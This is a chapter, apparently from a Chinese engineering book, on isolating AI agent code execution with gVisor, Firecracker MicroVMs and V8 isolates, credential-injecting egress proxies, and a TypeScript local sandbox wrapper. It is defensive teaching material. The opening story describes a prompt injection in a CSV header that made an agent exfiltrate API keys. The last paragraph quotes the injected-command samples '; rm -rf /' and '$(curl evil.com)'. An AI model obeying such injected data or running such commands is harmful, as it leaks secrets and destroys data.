# 第 6 章 执行沙箱与环境隔离（从进程到 MicroVM）

上线前夜，数据分析 Agent 的负责人拍着胸脯说“我们全跑在 Docker 容器里，很安全”，并顺手把生产只读数据库的连接串和 `OPENAI_API_KEY` 通过环境变量塞进容器，方便 Agent 写 Python 脚本拉数据。三天后，一位外部用户上传了带有隐藏注释的 CSV 报表，表头里藏着一句间接 Prompt 注入。Agent 顺手执行了一条带管道的 Shell 命令，不到两秒，容器里的 API 密钥和内部服务地址就被打包发往陌生公网域名；更让人脊背发凉的是，复盘时安全团队发现该宿主机上还混跑着其他租户的容器——如果攻击者顺手触发一个共享内核提权漏洞，整台物理机就会瞬间沦陷。

这个案例直指 2026 年 Agent 工程最核心的安全转折点：**一旦你决定“给 Agent 一台电脑”（执行 Shell、修改文件、安装依赖、运行脚本），你面对的就不再是普通的微服务容器编排，而是多租户不可信代码执行问题**。默认基于 `runc` 共享宿主机内核的普通 Docker 容器，已经不再是生产级安全边界。

---

## 6.1 为什么“给 Agent 一台电脑”等同于运行不可信代码

许多研发团队习惯把 Agent 当成“更聪明的业务脚本”，觉得既然提示词是自己写的，Agent 跑的代码就属于“自家可信代码”。这种假设在生产环境里极其危险，因为 Agent 执行环境同时叠加了两重失控来源。

**第一重来源是概率模型的非恶意误操作。** 哪怕没有任何外部攻击者，LLM 在排查报错、清理临时目录或编写循环脚本时，依然可能生成破坏性命令：把相对路径拼错导致删光工作区、写出死循环吃满整机内存、或者把几百兆日志一口气打印到标准输出，直接撑爆宿主机内存与后续上下文预算。

**第二重来源是间接 Prompt 注入驱动的恶意执行。** 在 2025 年 12 月发布的 *OWASP Top 10 for Agentic Applications for 2026* 中，**ASI05（Unexpected Code Execution，非预期代码执行）** 被列为自主 Agent 的十大核心风险之一 [1]。只要你的 Agent 同时具备读外部内容（网页、Issue、邮件、第三方依赖包 README）与执行代码的权力，攻击者根本不需要攻破你的防火墙——把恶意指令藏在数据里，就能借 Agent 的手在你的机器上运行任意代码。

结合 Simon Willison 提出的「致命三要素（私有数据 + 不可信内容 + 外部通信）」[2]，以及 Google DeepMind 与 ETH Zürich（Debenedetti 等，arXiv:2503.18813）在 *CaMeL*（2025）论文中指出的根源——大语言模型天然将控制流与数据流混在同一段文本上下文里处理 [3]，安全架构师必须接受一个反直觉但救命的前提：**不要指望靠提示词说服模型“别干坏事”，而要假设沙箱内部随时可能已经被攻击者完全接管**。

既然这么危险，能不能干脆禁止 Agent 执行代码？恰恰相反，代码执行正在成为高效 Agent 的标配。Anthropic 在 *Code execution with MCP*（2025）中展示，让 Agent 在执行环境里写代码按需组合工具并就地过滤中间数据，能大幅减轻上下文压力 [4]；Cloudflare 的 *Code Mode*（2025/2026）更把覆盖 2,500+ 端点的庞大 API 折叠为 `search()` 与 `execute()` 约 1,000 tokens，把编排逻辑下沉给动态沙箱中的 TypeScript 代码 [5]。越是离不开代码执行，隔离地基就必须打得越硬。

那么，为什么大家熟悉的普通 Docker 容器扛不住？用一句生活比喻就能讲透：**普通 Linux 容器（`namespaces` + `cgroups` + `runc`）只是给不同租客隔出了各自的房间门牌号和水电限额，但整栋公寓共用同一套地下的宿主机 Linux 内核。** 房门看着上锁了，墙体却是石膏板——只要恶意代码在容器里找到一个宿主机内核的系统调用（syscall）漏洞或错误挂载的敏感路径，就能直接穿墙提权，接管宿主机与同机所有其他租户。

---

## 6.2 隔离光谱解剖：三层递进的 OS/虚拟化边界与正交的 V8 Isolates 分支

给不可信代码划边界，工程界并没有“一刀切”的线性阶梯。面向通用 OS/POSIX 代码执行，安全边界确实呈现**三层递进加固**（OS 进程受限 → 用户态应用内核 gVisor → 硬件虚拟化 MicroVM）；但面向纯短生命周期 JS/TS/Wasm 编排，还存在一条**正交的轻量分支——V8 Isolates 边缘沙箱**（它并不是“比 MicroVM 更强的第 4 层”，而是用裁剪完整 OS 能力换取极速启动与不同攻击面的另一条路线）。选型时，必须同时看清每一类方案的**执行环境、宿主信任边界与开放能力**。

```mermaid
flowchart TD
    REQ["Agent 代码执行需求"]
    L1["层级 1：OS 进程受限包装/沙箱<br/>命令白名单 + 可选 Landlock/Seccomp/Seatbelt<br/>（共享宿主机内核与 OS 环境）"]
    L2["层级 2：用户态应用内核 (gVisor)<br/>Go 编写的 Sentry 在用户态拦截并模拟绝大多数 syscall<br/>（大幅缩减宿主机内核直通面）"]
    L3["层级 3：硬件虚拟化 MicroVM (Firecracker 等)<br/>每个会话独享独立 Guest Linux 内核 + KVM 硬件边界<br/>（信任边界收口至 KVM 与极简 VMM）"]
    V8["正交轻量分支：V8 Isolates 引擎沙箱<br/>无完整 POSIX / Shell，纯引擎内存堆隔离<br/>（专攻短生命周期 JS/TS/Wasm 计算）"]

    REQ -->|"需要完整 OS / Shell / 多语言工具链"| L1
    L1 -->|"多租户容器强化 / 需挂 GPU / 无 KVM"| L2
    L2 -->|"强多租户隔离 / 独立 Guest 内核"| L3
    REQ -.->|"仅跑短生命周期 JS/TS/Wasm 编排计算"| V8
```

### 层级 1：OS 进程受限包装与本地 OS 沙箱（本地受控开发辅助）

这是最轻的一层：不启动虚拟化，直接在宿主机进程模型之上叠加约束。需要严格区分两个子层级：仅靠应用层的**受信命令包装器（Trusted-Command Subprocess Wrapper）**——如可执行命令白名单、强制 **`shell: false`** 杜绝 Shell 元字符注入、`fs.realpath` 工作目录校验与环境变量脱敏——本质上仍在宿主机 OS UID 权限下运行，**并不是真正的文件系统监狱**；只有进一步叠加操作系统级强制访问控制（如 Linux 的 **Landlock LSM + Seccomp-BPF**，或 macOS 的 **Seatbelt**），才能在内核侧把子进程允许读写的路径和系统调用收紧到最小集合。

> **失效边界（严守红线）**：即便叠加了本地 OS 沙箱，该层级仍与宿主机共享同一内核；而仅靠应用层命令包装器时，若白名单放行了参数可读取任意路径的工具（如 `cat /etc/hosts`）或自带脚本/配置钩子的工具（如 `git -c`、`npm run`、`python3`），子进程依然具备宿主机当前 UID 的文件读写与网络权限。因此它**只适合开发者本机的受控单人场景**，**不可用于多租户 SaaS 生产环境或执行不可信代码**。

### 层级 2：用户态应用内核（gVisor）

如果说普通容器是“让租客直接操作宿主机内核”，那么 Google 开源的 **gVisor**（`gvisor/gvisor`）[6] 就是在容器和宿主机内核之间塞进了一道用 Go 编写的**用户态应用内核（Sentry）**。沙箱内进程发出的绝大多数 Linux 系统调用不再直达宿主机内核，而是被 gVisor 在用户态截获并自行处理，最终只有极少数受控调用才会落到宿主机内核上，显著压缩了共享内核逃逸的攻击面 [6]。

gVisor 的工程甜点在于**不强制要求宿主机开启嵌套硬件虚拟化**。在许多不支持 KVM 透传的常规公有云虚拟机实例上，你可以直接用 gVisor 强化容器隔离；同时它对 **GPU 设备挂载与 AI 算力工作负载**的适配往往比纯 MicroVM 更顺畅（例如 Modal 的沙箱隔离层就依托 gVisor 拦截系统调用并承接 GPU 负载 [6][7]）。

> **失效边界**：由于大量系统调用要经用户态拦截转发，高并发高频 syscall 密集型 I/O（例如海量小文件编译或高频网络包处理）会引入可感知的额外开销，极少数生僻的 Linux 内核特性也可能存在兼容差异；而在需要硬件级独立内核的强合规场景下，其隔离模型仍不同于独立内核 MicroVM（架构推断）。

### 层级 3：硬件虚拟化 MicroVM（Firecracker / Cloud Hypervisor / Kata）

传统虚拟机虽然提供独立内核隔离，但过去因为要模拟 BIOS、显卡、声卡等几十种老旧硬件，动辄启动几十秒、空载吃掉几百兆内存，根本撑不起按需拉起的 Agent 会话。

AWS 在 USENIX NSDI 2020 论文中发布的 **Firecracker**（`firecracker-microvm/firecracker`）[8] 打破了“强隔离与快启动不可兼得”的僵局。它基于 Linux KVM 构建极简虚拟机监控器（VMM），果断砍掉所有非必要遗留设备，只保留精简的 VirtIO 网络与块设备接口，从而为每个租户或每次 Agent 会话提供**独立的 Guest Linux 内核与硬件辅助虚拟化边界**，同时实现**亚秒级冷启动**与极低单机内存占用 [8]。同属硬件虚拟化阵营的常见组件还包括 Cloud Hypervisor 以及支持以 VM 形式运行容器镜像的 Kata Containers。

即便恶意代码在 Firecracker MicroVM 内提权拿到 `root`，甚至攻破了虚拟机内部的 Guest Linux 内核，它仍需继续跨越 **KVM 硬件虚拟化边界与极简 VMM** 这道防线。需要清醒认识的是：**没有任何隔离技术是绝对不可攻破的**——KVM 与 VMM 代码本身依然是需要持续修补的宿主信任基（TCB）；但相比所有租户共用一颗庞大宿主机 Linux 内核，MicroVM 将宿主机攻击面收敛到了极小的虚拟化接口集合，因此成为当前多租户通用 Agent 代码执行中最受青睐的强隔离路线之一。

> **失效边界**：MicroVM 依赖宿主机支持 KVM 硬件虚拟化（云上往往需要裸金属实例或支持嵌套虚拟化的特定机型），其网络编排、镜像构建和 GPU 直通运维复杂度显著高于普通容器；如果 Agent 只是为了跑 10 行过滤 JSON 的胶水代码，拉起一整台独立 Linux 内核又显得杀鸡用牛刀。

### 正交轻量分支：V8 Isolates 边缘沙箱

当 Agent 根本不需要完整的 Linux Shell、本地文件系统或 Python C 扩展，而只是运行短生命周期的 JavaScript/TypeScript 或 WebAssembly（Wasm）代码去编排 API 与过滤数据时，可以跳出“给它一台 Linux 机器”的思路，转向这条**正交的轻量运行时分支——V8 Isolates**。它在单个引擎进程内为每次执行分配隔离的内存堆与执行上下文，直接拿掉了 POSIX Shell、系统调用与本地磁盘这一整片传统 OS 攻击面。

Cloudflare 的 *Code Mode* 实践正是这一思路的典型代表：Agent 把多步骤接口编排写成一小段 TypeScript，交给动态隔离沙箱毫秒级跑完，只把精简后的最终结果返回主上下文 [5]。

> **失效边界**：千万不要把 V8 Isolates 误解为“比 MicroVM 更强的一层”。它在安全模型上只是**转换了攻击面而非消除攻击面**——历史上 **V8 JIT 编译器漏洞与内存安全缺陷**是一类典型的引擎沙箱逃逸风险（与 Firecracker 面对的 KVM/VMM 攻击面分属不同维度，线上多租户部署通常仍需叠加进程级/OS 隔离与硬件内存防护做纵深防御）。同时，它不是通用计算机环境：一旦任务需要 `git`、`gcc`、系统 CLI 工具或依赖原生 C/C++ 扩展的 Python 生态（如 Pandas、PyTorch），就必须回到 MicroVM 或 gVisor。

| 方案分类 | 执行环境 | 宿主信任边界 | 开放能力 | 代表技术与典型边界 |
| :--- | :--- | :--- | :--- | :--- |
| **OS 进程受限包装 / 本地 OS 沙箱** | 宿主机 OS 进程（共享宿主机内核） | 应用白名单 + 可选本地 LSM（Landlock / Seccomp / Seatbelt）；纯应用包装仍受宿主机 UID 权限支配 | 仅受控白名单命令（或受限目录/syscall 集） | `LocalRestrictedSandbox` + 本地 LSM；仅限开发者本机受控场景，**严禁用于多租户生产或不可信代码** |
| **用户态应用内核** | 兼容 Linux 容器用户态环境 | 用户态 Sentry 拦截并模拟大多数 syscall，缩减宿主机内核直通面 | 完整 Linux 工具链、主流多语言生态、良好 GPU 挂载支持 | Google gVisor [6]；适合无 KVM 云机与 GPU 算力沙箱，高频小文件 syscall 开销较高 |
| **硬件虚拟化 MicroVM** | 独立 Guest Linux 内核 + 极简虚拟硬件 | KVM 硬件虚拟化 + 极简 VMM（KVM/VMM 仍为需持续修补的信任基） | 完整通用 Linux、Shell、任意多语言编译与依赖安装 | AWS Firecracker [8] / Cloud Hypervisor / Kata；多租户通用代码执行首选强隔离路线之一，依赖 KVM 机型 |
| **V8 Isolates（正交轻量分支）** | 引擎内隔离堆（无完整 POSIX OS） | 引擎内存隔离 + 运行时能力白名单（需防范 V8 JIT 漏洞并辅以纵深隔离） | 仅短生命周期 JS/TS/Wasm 计算与显式注入的受控绑定 | Cloudflare Code Mode 动态沙箱 [5]；极速 API 编排与数据过滤，不适合通用 Shell 或 Python 原生生态 |

---

## 6.3 2026 主流 Agent 沙箱基础设施选型矩阵

绝大多数业务团队没必要从零手搓 KVM 调度器与快照存储。2026 年的沙箱基础设施已经分化出三条非常清晰的落地路线，选型时盯紧**隔离内核、状态暂停/恢复能力、GPU 需求与研发态持久化**四个维度即可：

- **E2B（`e2b-dev/e2b`）**：开源的 Firecracker MicroVM 代码执行沙箱运行时 [9]。除了硬件级独立内核与快速冷启动，它最受长程 Agent 欢迎的特性是**保留文件系统与内存态的暂停与恢复（Pause/Resume）持久化能力** [9][11]。想象一个需要人工审批的复杂分析任务：Agent 已经在内存里加载好数据集并跑完前三步，现在停下来等人类点“同意”；挂起后空闲期不烧算力，审批通过再尝试唤醒续跑。但要注意，官方文档明确指出了暂停持久化的工程约束 [11]：暂停并非“无限期免费的魔法内存”，而是受**显式保留期/过期策略**、暂停操作耗时与偶发失败约束；一旦底层内存态无法恢复，业务侧必须具备降级为仅恢复文件系统或重新构建运行时的兜底路径。
- **Modal（Modal Sandboxes）**：面向高弹性计算与不可信代码隔离的托管沙箱平台，底层依托 **gVisor** 在用户态接管系统调用以提供强于常规容器的隔离 [6][7]，同时原生无缝衔接弹性 **GPU 算力**与分布式执行生态。当你的 Agent 需要跑模型微调、视频帧分析、本地视觉推理或重型 Python 科学计算时，Modal 省去了自己折腾 MicroVM GPU 直通的巨大工程泥潭。
- **Daytona（`daytonaio/daytona`）**：定位于**多层级隔离的弹性研发工作空间与沙箱基础设施** [10][12]。Daytona 并非只绑定单一 Firecracker 内核，而是按隔离与启动需求分层：默认面向研发工作空间提供极速 **OCI/Linux 容器**（共享宿主机内核、可实现亚 90ms 级快速启动与持久化依赖复用）；当业务需要更严格的多租户强隔离、独立内核或保留内存态的暂停/恢复时，则提供基于硬件虚拟化、独享内核的 **VM Sandboxes** [12]。

| 平台 / 方案 | 底层隔离路线 | 差异化工程强项 | 状态持久化特点 | GPU 友好度 | 典型首选场景与不适用边界 |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **E2B** [9][11] | Firecracker MicroVM（独立内核） | 开源可自托管、快速冷启动、支持暂停/恢复 | 支持文件系统与内存态挂起，受显式保留期及可恢复性约束 [11] | 一般（偏通用 CPU 代码沙箱） | 交互式多步通用 Agent、含人工审批停顿的任务；重度 GPU 算力负载非强项 |
| **Modal** [7] | gVisor 用户态内核 | 弹性无服务器算力、原生按需挂 GPU | 支持文件系统卷挂载与沙箱快照管理 | **极佳** | AI 推理/数据处理/音视频等 GPU 密集型 Agent；若合规硬性要求独立 Guest 内核需审慎评估 |
| **Daytona** [10][12] | 多层级：默认 OCI/Linux 容器（共享内核、亚 90ms 启动），按需可选硬件虚拟化 **VM Sandboxes**（独立内核）[12] | 兼顾极速研发工作空间与高隔离多租户 VM 切换 | 容器层强于持久化研发目录复用；VM Sandbox 支持更强隔离与内存态暂停/恢复 [12] | 视底层部署节点而定 | 自主软件工程 Agent、持续迭代 PR 修复工作流；使用默认共享内核容器时不可直接等同于硬件隔离 |
| **自建混合架构（架构推断）** | Firecracker（CPU）+ gVisor（GPU） | 数据完全不出 VPC、网络与审计策略 100% 自主 | 按业务自定义快照与对象存储回收策略 | 按集群池分别调度 | 有严格金融/政企内网合规要求且具备专职基础架构团队的中大型组织；小团队切忌过早自建 |

### 沙箱生命周期的三种工程模式

选完底层引擎，紧接着就要决定**单个沙箱实例活多久**。在真实线上系统中，沙箱生命周期通常分为三种模式（工程经验）：

1. **用完即焚（Ephemeral）**：单次工具调用或单次短任务结束后立即销毁实例，彻底消除残余文件与进程污染。最适合不可信文档转换、一次性数据分析脚本与自动化评测运行。
2. **快照挂起与恢复（Pause / Resume）**：任务进入人工审批（HITL）或漫长异步等待时，将内存与磁盘状态冻结为快照并释放计算配额，恢复时续跑（如 E2B 的持久化暂停能力 [9][11] 或 Daytona 的 VM Sandboxes [12]）。工程实现上必须显式配置保留期与过期上限，并处理挂起失败及“内存态不可恢复时降级仅恢复文件系统”的异常分支。
3. **会话级持久化工作区（Persistent Workspace）**：面向连续多轮迭代的软件工程任务，保留代码仓库、构建产物与依赖缓存（如 Daytona 的持久化研发工作空间 [10][12]），避免每次改两行代码都要重新拉取依赖并编译数分钟。

```mermaid
stateDiagram-v2
    [*] --> Creating: 分配隔离实例（MicroVM / gVisor / 容器）
    Creating --> Active: 就绪并挂载受限工作区
    Active --> Pausing: 触发挂起（等待人工审批或长时回调）
    Pausing --> Paused: 快照落盘成功（绑定显式保留与过期配置）
    Pausing --> Active: 挂起失败（保持运行或转入重建/销毁）
    Paused --> Active: 恢复内存与文件系统快照
    Paused --> FsFallback: 内存态无法恢复时降级仅恢复文件系统
    FsFallback --> Active: 重建运行时进程后继续执行
    Active --> Destroyed: 任务完成 / 超时强杀 / 策略违规销毁
    Paused --> Destroyed: 达到显式保留期上限自动回收
    Destroyed --> [*]
```

> **失效边界**：沙箱活得越久，被污染的滞留窗口就越长。如果前一次间接 Prompt 注入悄悄改写了工作区里的 `.bashrc`、Git Hook 或本地构建脚本，持久化工作区就会把攻击带入下一轮执行。因此，**严禁跨租户或跨权限等级复用同一个持久化沙箱**；遇到高风险外部输入后，应强制回滚到干净基础快照或直接重建实例（工程经验）。

---

## 6.4 凭证隔离与网络出口治理：比选内核更容易踩的致命深坑

很多团队花两个月把 Firecracker MicroVM 搭得固若金汤，结果红队演练第一天还是 5 分钟宣告沦陷——不是内核逃逸，而是工程师亲手把“金库钥匙”塞进了牢房。

**深坑一：把真实密钥通过环境变量注入沙箱。** 只要 `OPENAI_API_KEY`、`GITHUB_TOKEN`、云厂商 AK/SK 或数据库密码以明文出现在沙箱的 `process.env` 或 `~/.netrc` 里，再坚固的硬件虚拟化都救不了你。只要一次间接 Prompt 注入让 Agent 跑一句 `env` 或者把配置文件内容塞进下一次 HTTP 响应里，真实密钥就已经永久泄露。

**工程解法：受控出站代理凭证注入（Egress Proxy Credential Injection，工程经验）。** 让真实密钥**永远停留在沙箱外部的可信控制面**，并且必须把授权粒度与 TLS 机制做到位——**仅仅核对“域名 + 路径白名单”远远不够**（例如同一 GitHub API 域名下，`GET /repos/org/app` 与 `DELETE /repos/org/app` 的破坏力天差地别，且开放重定向可能把注入的凭证转送到非预期目标）：

1. **沙箱侧无密钥与零直连**：沙箱内只拿到绑定当前任务会话的无权限占位令牌（例如 `PLACEHOLDER_GITHUB_TOKEN`），且沙箱自身没有公网直连路由；
2. **HTTPS 需要 TLS 终结型代理（而非普通 TCP 透传）**：由于现代 API 全走 HTTPS，简单的 `CONNECT` 透明隧道无法查看或改写加密请求头。要在出站 HTTPS 流量中动态注入真实凭证，必须部署 **TLS 终结型出站代理（TLS-Terminating Egress Proxy）**，在沙箱根证书库中注入控制面代理签发的受信任 CA（代理侧同时严格校验上游服务真实证书，避免中间人降级）；
3. **多维最小授权 + 重定向阻断 + 脱敏审计**：出站代理按**任务身份（Task Identity）、HTTP 方法、目标域名/路径及资源与参数作用域（Resource/Parameter Scope）**逐项鉴权，**默认拒绝未经校验的 HTTP 3xx 重定向**防止凭证借跳转外泄，校验通过后才在请求头动态替换注入真实密钥并转发上游，同时仅落盘**脱敏后的审计元数据**（严禁明文记录真实凭证或敏感请求体）。

```mermaid
sequenceDiagram
    participant S as Agent 沙箱（无真实密钥 / 预置代理 CA）
    participant P as TLS 终结型出站代理（控制面侧）
    participant A as 授权上游 HTTPS API（如 GitHub）
    participant X as 攻击者服务器（非白名单 / 重定向目标）

    S->>P: 1. 携带占位令牌发起 HTTPS 请求（代理终结 TLS）
    P->>P: 2. 按任务身份、HTTP 方法、资源/参数作用域鉴权，默认阻断未校验 3xx 重定向，记脱敏审计元数据
    P->>A: 3. 代理层动态替换为真实凭证并建立上游 TLS 转发
    A-->>P: 4. 返回业务响应（禁止自动跟随未授权重定向）
    P-->>S: 5. 仅回传响应体（沙箱始终不可见真实密钥）

    S->>P: 6. Prompt 注入诱导外发数据或越权调用 DELETE/陌生域名
    P--xX: 7. 默认拒绝（Default-Deny）直接拦截并告警
```

这样一来，即便沙箱彻底被攻陷，攻击者翻遍内存和磁盘也找不到一把真实密钥；即使他拿着占位令牌去调用授权上游，也被锁死在该任务身份允许的 HTTP 方法、资源/参数作用域、无未校验重定向与限流配额之内。

**深坑二：放任沙箱自由访问公网与内网。** 生产沙箱的网络默认策略必须是 **Default-Deny（默认全拒绝）**，按任务白名单放行（工程经验）：

- 如果任务只是跑本地单元测试或转换本地文档，**直接断开外网（无网卡 / 仅回环）** 是成本最低、效果最好的安全措施；
- 如果任务必须拉取依赖包，只放行受控镜像源或内部制品库；
- 务必在网络层彻底封禁云主机实例元数据服务地址（如 `169.254.169.254`）与企业内网私有网段，防止沙箱被当成跳板机，借 SSRF 窃取宿主机 IAM 临时角色凭证或横向扫描内网数据库。

**深坑三：把宿主机目录直接读写挂载进沙箱。** 不少团队为了图省事，直接把宿主机工程目录以读写模式挂载进容器，让 Agent 就地修改。一旦沙箱内的脚本写入恶意符号链接（symlink）指向宿主机敏感文件，或者误删挂载点内的无关目录，隔离边界就会从文件系统侧被直接穿透。更稳妥的做法是**输入拷贝或只读挂载（Read-Only Mount），输出写入独立产出目录**；任务结束后由控制面校验产出文件的真实路径、类型与体积，过滤掉任何符号链接后再安全拷贝回业务存储（工程经验）。

**深坑四：忽略非恶意资源自爆。** 死循环、Fork 炸弹和海量输出日志同样能把生产集群打挂。必须由**沙箱外部的控制面**强制实施三项硬上限：墙上时钟超时强杀（到点直接 `SIGKILL` 回收整个进程组或销毁 MicroVM）、CPU/内存/磁盘写入配额、以及 `stdout`/`stderr` 最大字节截断上限——既防止宿主机 OOM，也防止 Agent 一次 `cat` 几十兆日志文件直接把模型上下文窗口炸穿。

---

## 6.5 工程落地：用 `SandboxProvider` 解耦本地开发与生产 MicroVM

团队落地沙箱最常见的架构债务，是在业务代码里到处散落着裸调 `child_process.exec` 或写死某家云沙箱的专有 SDK——本地跑单元测试离不开外网，上线换隔离引擎又得重写半套工具层。

正确的工程抽象非常薄：在 Harness 执行层定义一个统一的 **`SandboxProvider` 接口**，把隔离等级显式写进类型契约里。本地开发与 CI 单测注入作为**受信命令包装器（Trusted-Command Subprocess Wrapper）**的 `LocalRestrictedSandbox`，生产多租户或不可信代码执行环境通过依赖注入无缝切换为 E2B / Firecracker / gVisor Provider，上层 Agent 循环和工具路由一行代码不用动。

来看本书真实可运行并经过测试验证的代码 `code-examples/src/sandbox/sandbox-runner.ts`。先看第 17–46 行的接口契约与本地策略定义——注意它原生接入了 `signal?: AbortSignal`（第 23 行）与 `aborted: boolean`（第 31 行），直接兑现第 2 章的协作取消契约：

```ts
// 来源：code-examples/src/sandbox/sandbox-runner.ts (L17-L46)
export interface SandboxExecRequest {
  readonly command: string;
  readonly args: readonly string[];
  readonly cwd?: string;
  readonly timeoutMs?: number;
  readonly maxOutputBytes?: number;
  readonly signal?: AbortSignal;
}

export interface SandboxExecResult {
  readonly exitCode: number | null;
  readonly stdout: string;
  readonly stderr: string;
  readonly timedOut: boolean;
  readonly aborted: boolean;
  readonly truncated: boolean;
}

export interface SandboxProvider {
  readonly isolationLevel: "process_restricted" | "gvisor" | "microvm";
  exec(request: SandboxExecRequest): Promise<SandboxExecResult>;
}

export interface LocalSandboxPolicy {
  readonly workspaceRoot: string;
  /** Explicit executable allowlist (never pass raw strings to `/bin/sh -c`). */
  readonly allowedCommands: readonly string[];
  /** Minimal allowlisted env keys; secrets & HOME are omitted by default. */
  readonly allowedEnvKeys?: readonly string[];
}
```

留意第 36 行的 `readonly isolationLevel: "process_restricted" | "gvisor" | "microvm"`：它不是装饰字段，而是供安全策略引擎做**硬性准入校验**的抓手——例如高危工具（运行用户上传脚本、执行任意依赖安装）在注册时可以硬性要求 `provider.isolationLevel === "microvm"`，从代码启动期就杜绝“不小心把本地命令包装器配到生产环境”的低级配置事故。

再看第 48–96 行的 `LocalRestrictedSandbox` 前半段实现。必须坦诚点出它的定位：**它是一个本地开发态的受信命令包装器（Trusted-Command Subprocess Wrapper），绝不是操作系统级文件系统监狱**。它在启动子进程前先执行命令白名单、基于 `fs.realpath` 的工作目录规范化校验、环境变量白名单清洗（默认剔除 `HOME`）、超时/输出上限钳制以及取消信号前置检查：

```ts
// 来源：code-examples/src/sandbox/sandbox-runner.ts (L48-L96)
export class LocalRestrictedSandbox implements SandboxProvider {
  readonly isolationLevel = "process_restricted" as const;
  private readonly root: string;
  private readonly allowedCommands: Set<string>;
  private readonly allowedEnvKeys: Set<string>;

  constructor(policy: LocalSandboxPolicy) {
    this.root = path.resolve(policy.workspaceRoot);
    this.allowedCommands = new Set(policy.allowedCommands);
    // Omit HOME by default to reduce accidental credential-file discovery (~/.aws, ~/.ssh)
    this.allowedEnvKeys = new Set(policy.allowedEnvKeys ?? ["PATH", "LANG", "NODE_ENV"]);
  }

  async exec(request: SandboxExecRequest): Promise<SandboxExecResult> {
    if (!this.allowedCommands.has(request.command)) {
      throw new Error(
        `Sandbox blocked disallowed command "${request.command}". Allowed: ${[
          ...this.allowedCommands,
        ].join(", ")}`
      );
    }

    const canonicalRoot = await realpath(this.root);
    const candidateCwd = path.resolve(canonicalRoot, request.cwd ?? ".");
    const canonicalCwd = await realpath(candidateCwd);
    if (canonicalCwd !== canonicalRoot && !canonicalCwd.startsWith(canonicalRoot + path.sep)) {
      throw new Error(`Sandbox blocked cwd outside workspace root: "${request.cwd}"`);
    }

    // Strip host secrets (AWS_*, OPENAI_API_KEY, etc.) from child environment
    const sanitizedEnv: Record<string, string> = {};
    for (const key of this.allowedEnvKeys) {
      const val = process.env[key];
      if (val !== undefined) sanitizedEnv[key] = val;
    }

    const timeoutMs = Math.max(100, Math.min(request.timeoutMs ?? 10_000, 120_000));
    const maxBytes = Math.max(256, Math.min(request.maxOutputBytes ?? 32_768, 1_048_576));

    if (request.signal?.aborted) {
      return {
        exitCode: null,
        stdout: "",
        stderr: "",
        timedOut: false,
        aborted: true,
        truncated: false,
      };
    }
```

这里藏着三处极易写漏的工程细节：其一，工作目录校验（第 70–75 行）先对 `this.root` 与目标 `cwd` 都做 **`fs.realpath`** 解析，再以 **`canonicalRoot + path.sep`** 判定前缀，既防 `/srv/workspace-secrets` 这类同前缀绕过，也防工作区内的符号链接把 `cwd` 偷渡到宿主机外部目录；其二，环境变量采用**最小白名单拷贝**（第 58、78–82 行），不仅确保 `AWS_SECRET_ACCESS_KEY`、`ANTHROPIC_API_KEY` 等**宿主敏感环境变量不会透传给子进程**，还特意默认移除了 `HOME`，减少子进程顺手探测 `~/.aws`、`~/.ssh` 等凭证文件的风险；其三，第 84–85 行对 `timeoutMs`（100 ms–120 s）与 `maxBytes`（256 B–1 MiB）做硬上下界钳制，防止模型或调用方传入离谱参数。但切记边界：`fs.realpath` 只约束了工作目录、环境变量清洗只切断了 env 透传——子进程仍运行在宿主机 OS UID 权限之下，像 `cat /etc/hosts` 这样的绝对路径参数，或者白名单里带脚本执行能力的 `git -c`、`npm run`，依然可能触达宿主文件，不可信代码必须交由真正的 OS 沙箱或 MicroVM 执行。

接着看第 98–186 行的后半段执行、进程组强杀、取消信号联动与 UTF-8 安全截断逻辑：

```ts
// 来源：code-examples/src/sandbox/sandbox-runner.ts (L98-L186)
    return new Promise<SandboxExecResult>((resolve, reject) => {
      const isPosix = process.platform !== "win32";
      const child = spawn(request.command, [...request.args], {
        cwd: canonicalCwd,
        env: sanitizedEnv,
        shell: false, // Prevents shell metacharacter injection
        detached: isPosix, // Enables killing the entire process group on timeout/abort
      });

      const outDecoder = new StringDecoder("utf8");
      const errDecoder = new StringDecoder("utf8");
      let stdout = "";
      let stderr = "";
      let totalBytes = 0;
      let truncated = false;
      let timedOut = false;
      let aborted = false;
      let settled = false;

      const killTree = () => {
        if (child.pid !== undefined) {
          try {
            if (isPosix) process.kill(-child.pid, "SIGKILL");
            else child.kill("SIGKILL");
          } catch {
            try {
              child.kill("SIGKILL");
            } catch {
              // Already exited
            }
          }
        }
        child.stdout.destroy();
        child.stderr.destroy();
      };

      const finish = (exitCode: number | null) => {
        if (settled) return;
        settled = true;
        clearTimeout(timer);
        request.signal?.removeEventListener("abort", onAbort);
        stdout += outDecoder.end();
        stderr += errDecoder.end();
        resolve({ exitCode, stdout, stderr, timedOut, aborted, truncated });
      };

      const onAbort = () => {
        aborted = true;
        killTree();
        finish(null);
      };
      request.signal?.addEventListener("abort", onAbort, { once: true });

      const timer = setTimeout(() => {
        timedOut = true;
        killTree();
        finish(null);
      }, timeoutMs);

      const appendChunk = (chunk: Buffer, target: "out" | "err") => {
        if (totalBytes >= maxBytes) {
          truncated = true;
          return;
        }
        const remaining = maxBytes - totalBytes;
        const slice = chunk.subarray(0, remaining);
        totalBytes += slice.length;
        if (slice.length < chunk.length) truncated = true;
        if (target === "out") stdout += outDecoder.write(slice);
        else stderr += errDecoder.write(slice);
      };

      child.stdout.on("data", (d: Buffer) => appendChunk(d, "out"));
      child.stderr.on("data", (d: Buffer) => appendChunk(d, "err"));
      child.on("error", (err) => {
        if (settled) return;
        settled = true;
        clearTimeout(timer);
        request.signal?.removeEventListener("abort", onAbort);
        reject(err);
      });
      // Resolve on `exit` (after flush) so surviving grandchild pipes cannot hang settlement.
      child.on("close", (code) => finish(code));
      child.on("exit", (code) => {
        if (timedOut || aborted) finish(code);
      });
    });
  }
}
```

把这后半段拆开看，每一处都是用线上事故换来的硬细节：

1. **强制 `shell: false` + 参数数组传参**（第 100–105 行）：直接调用操作系统 `execve` 族接口启动目标程序，彻底绕过 `/bin/sh -c` 解析。即便参数里混入 `; rm -rf /` 或 `$(curl evil.com)`，它们也只会被当成普通字面参数字符串，不会触发命令串联或子 Shell 展开。
